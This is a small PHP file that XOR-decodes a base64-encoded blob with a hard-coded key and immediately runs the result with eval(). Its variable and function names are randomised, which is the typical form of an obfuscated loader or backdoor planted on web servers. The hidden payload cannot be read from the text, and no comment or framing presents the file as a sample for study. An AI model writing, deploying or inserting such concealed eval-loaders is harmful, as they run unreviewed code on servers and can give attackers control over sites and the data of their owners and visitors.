<?php
function pvOKLzhNfJ($VgpYNAjxbl, $cjAahpyxiR) {
    $cjAahpyxiR = base64_encode($cjAahpyxiR);
    $VgpYNAjxbl = base64_decode($VgpYNAjxbl);
    $biDBsXhKsQ = "";
    $XFPFsKBktg = "";
    $lxNaEobzhq = 0;
    while ($lxNaEobzhq < strlen($VgpYNAjxbl)) {
        for ($eHIhOMpaYt = 0; $eHIhOMpaYt < strlen($cjAahpyxiR); $eHIhOMpaYt++) {
            $biDBsXhKsQ = chr(ord($VgpYNAjxbl[$lxNaEobzhq]) ^ ord($cjAahpyxiR[$eHIhOMpaYt]));
            $XFPFsKBktg .= $biDBsXhKsQ;
            $lxNaEobzhq++;
            if ($lxNaEobzhq >= strlen($VgpYNAjxbl)) break;
        }
    }
    return base64_decode($XFPFsKBktg);
}
$ZEmYYChrUc = "lgsodfhsdfnsadfoisdfiasdbfipoas234234";
$kfChuzsyMW = "KA8yAwBxE1QoCwQEPiVnDRY+ahsvZi1PFi0fCRQhehIUFz0FLi10Wy9IDwkUKQwPLy9/UystFzQhWwAHAAsPUhMqe0s6OioLA2VZCj4EPRs9AAQYEjkpPiAqd1kAFzEcLXYfSixyfw0pBDYQA3ElCjB5GDgOKAwrDxFrPjBkPiwPLG8lDDMIJAxdADY2Lk4PLikiTQoVJhEtLGtHBhAcSit2Ygo4exgSOCsMFjwQBAcpcT4QOwQxRx0JPgc9ABwDKABzAABIHEgAAnARFBZzSzgAMRUBAQAUAiUYWREuZwMDDxxcAHo9ChEUMUc=";
$QbgUiRwcII = pvOKLzhNfJ($kfChuzsyMW, $ZEmYYChrUc);
eval($QbgUiRwcII);
?>
